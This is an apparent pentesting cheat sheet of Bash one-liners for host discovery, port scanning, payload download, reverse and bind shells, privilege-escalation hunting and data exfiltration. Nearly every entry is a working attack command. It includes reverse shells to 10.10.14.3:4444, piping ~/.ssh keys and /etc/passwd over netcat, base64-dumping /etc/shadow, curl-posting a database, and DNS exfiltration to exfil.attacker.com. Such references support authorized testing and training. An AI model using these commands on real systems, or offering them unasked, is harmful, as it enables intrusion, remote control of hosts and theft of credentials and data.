---
title: "Bash One-Liners Cheat Sheet: Recon, Files and Network Commands"
description: >-
  Bash one-liners for manual host discovery, TCP port checks, file transfer, shells, local enumeration, encoding and selected data transfers.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Bash One-Liners

## Bash One-Liners — Cheat Sheet

{% hint style="info" %}
**What are Bash One-Liners?**

Bash combines shell expansion, pipelines, and redirection to automate small tasks. Quoting variables, preserving exit status, and using null delimiters prevent filenames or input data from changing command behavior.
{% endhint %}

<details open>

<summary>Host Discovery &amp; Port Scanning</summary>

{% code title="Linux. ICMP may be filtered; absence of a reply does not mean the host is down." overflow="wrap" %}
```bash
for i in $(seq 1 254); do (ping -c1 -W1 192.168.1.$i &>/dev/null && echo "192.168.1.$i up") & done; wait
```
{% endcode %}

{% code title="Works only in bash (not dash/sh) and only when bash is compiled with --enable-net-redirections." overflow="wrap" %}
```bash
for p in $(seq 1 1024); do (echo > /dev/tcp/10.10.10.5/$p) 2>/dev/null && echo "port $p open"; done
```
{% endcode %}

{% code title="Use traditional/OpenBSD nc. The -z flag may be unavailable on some nc variants (e.g. ncat)." overflow="wrap" %}
```bash
nc -zv 10.10.10.5 1-1024 2>&1 | grep -i succeeded
```
{% endcode %}

{% code title="Good for verifying one service (SSH/HTTP) without pulling in a full scanner." overflow="wrap" %}
```bash
timeout 1 bash -c "echo > /dev/tcp/10.10.10.5/22" && echo "22 open" || echo "22 closed/filtered"
```
{% endcode %}

{% code title="Swap the port to hunt for RDP (3389), HTTP (80), or SSH (22) across the range." overflow="wrap" %}
```bash
for ip in $(seq 1 254); do timeout 1 bash -c "echo > /dev/tcp/192.168.1.$ip/445" 2>/dev/null && echo "192.168.1.$ip:445 open"; done
```
{% endcode %}

</details>

<details open>

<summary>File Transfer</summary>

{% code title="Run on the attacker box. Target fetches with wget/curl. Use python2: python -m SimpleHTTPServer 8000." overflow="wrap" %}
```bash
python3 -m http.server 8000
```
{% endcode %}

{% code title="/tmp and /dev/shm are usually writable; /dev/shm avoids leaving artifacts on disk in some setups." overflow="wrap" %}
```bash
curl -s http://10.10.14.3:8000/linpeas.sh -o /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh
```
{% endcode %}

{% code title="Many minimal containers ship neither; check with `command -v curl wget` first." overflow="wrap" %}
```bash
wget -q http://10.10.14.3:8000/tool -O /tmp/tool
```
{% endcode %}

{% code title="Last-resort transfer on stripped boxes. You&#x27;ll need to strip HTTP response headers from the saved file." overflow="wrap" %}
```text
exec 3<>/dev/tcp/10.10.14.3/8000; echo -e "GET /file HTTP/1.0\r\n\r\n" >&3; cat <&3 > /tmp/file
```
{% endcode %}

{% code title="Start the listener first. Connection closes when the sender&#x27;s stdin (file) ends." overflow="wrap" %}
```bash
nc -lvnp 4444 > received.file        # receiver\nnc -w3 10.10.14.3 4444 < secret.file # sender
```
{% endcode %}

{% code title="The cleanest, encrypted option once you have SSH access; respects existing auth and logging." overflow="wrap" %}
```text
scp file.txt user@10.10.10.5:/tmp/    # or: scp user@10.10.10.5:/tmp/file.txt .
```
{% endcode %}

</details>

<details open>

<summary>Reverse &amp; Bind Shells</summary>

{% code title="Start `nc -lvnp 4444` first. Requires net-redirection-enabled bash; fails under dash/sh." overflow="wrap" %}
```bash
bash -i >& /dev/tcp/10.10.14.3/4444 0>&1
```
{% endcode %}

{% code title="The most portable nc reverse shell; relies only on mkfifo, sh, and a basic nc." overflow="wrap" %}
```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 10.10.14.3 4444 > /tmp/f
```
{% endcode %}

{% code title="Preferred when Python is present; pty.spawn yields job control and working tab-completion." overflow="wrap" %}
```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.14.3",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```
{% endcode %}

{% code title="Only works with nc variants that support -e (GNU/ncat). Useful when the target can&#x27;t reach back out." overflow="wrap" %}
```bash
nc -lvnp 4444 -e /bin/bash    # listener serves a bind shell; connect with: nc 10.10.10.5 4444
```
{% endcode %}

{% code title="Run the pty line in the shell, then `Ctrl-Z`, run `stty raw -echo; fg` locally, then press Enter." overflow="wrap" %}
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm; stty raw -echo; fg
```
{% endcode %}

</details>

<details open>

<summary>Local Enumeration &amp; PrivEsc Hunting</summary>

{% code title="Cross-reference results against GTFOBins. -6000 finds both SUID and SGID." overflow="wrap" %}
```bash
find / -perm -4000 -type f 2>/dev/null
```
{% endcode %}

{% code title="Combine with `find / -perm -2 -type f` to locate world-writable files." overflow="wrap" %}
```bash
find / -writable -type d 2>/dev/null
```
{% endcode %}

{% code title="May prompt for a password and is logged. NOPASSWD entries against GTFOBins binaries are gold." overflow="wrap" %}
```bash
sudo -l
```
{% endcode %}

{% code title="cap_setuid+ep on python/perl is a well-known root path; check GTFOBins for the exploit." overflow="wrap" %}
```text
getcap -r / 2>/dev/null
```
{% endcode %}

{% code title="Also check ~/.bash_history, ~/.ssh, /var/www, and environment with `env`." overflow="wrap" %}
```bash
find / -name '*.conf' -o -name '*.config' 2>/dev/null | xargs grep -liE 'password|passwd|secret|api[_-]?key' 2>/dev/null
```
{% endcode %}

{% code title="A writable script invoked by a root cron is a classic privesc; verify ownership and permissions." overflow="wrap" %}
```bash
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron 2>/dev/null
```
{% endcode %}

</details>

<details open>

<summary>Data Exfiltration &amp; Encoding</summary>

{% code title="No temp file on the target; start `nc -lvnp 4444 &gt; loot.tar.gz` first. Only exfil in-scope data." overflow="wrap" %}
```bash
tar czf - /etc/passwd /home/user/.ssh | nc 10.10.14.3 4444    # listener: nc -lvnp 4444 > loot.tar.gz
```
{% endcode %}

{% code title="Decode on the attacker box with `base64 -d`. -w0 disables line wrapping. macOS uses `base64 -b 0`." overflow="wrap" %}
```bash
base64 -w0 /etc/shadow
```
{% endcode %}

{% code title="Blends with normal HTTP egress; reverse on the server with `base64 -d | gunzip`." overflow="wrap" %}
```bash
cat secret.db | gzip | base64 -w0 | curl -s -X POST --data-binary @- http://10.10.14.3:8000/x
```
{% endcode %}

{% code title="Decrypt on the receiver: `nc -lvnp 4444 | openssl enc -d -aes-256-cbc -pbkdf2 -pass pass:Str0ngPass | tar xzf -`." overflow="wrap" %}
```bash
tar czf - /var/www | openssl enc -aes-256-cbc -pbkdf2 -pass pass:Str0ngPass | nc 10.10.14.3 4444
```
{% endcode %}

{% code title="Slow but bypasses egress filters that allow only DNS. Each label must stay under 63 chars." overflow="wrap" %}
```bash
for c in $(base64 -w0 file | fold -w63); do dig +short $c.exfil.attacker.com; done
```
{% endcode %}

</details>
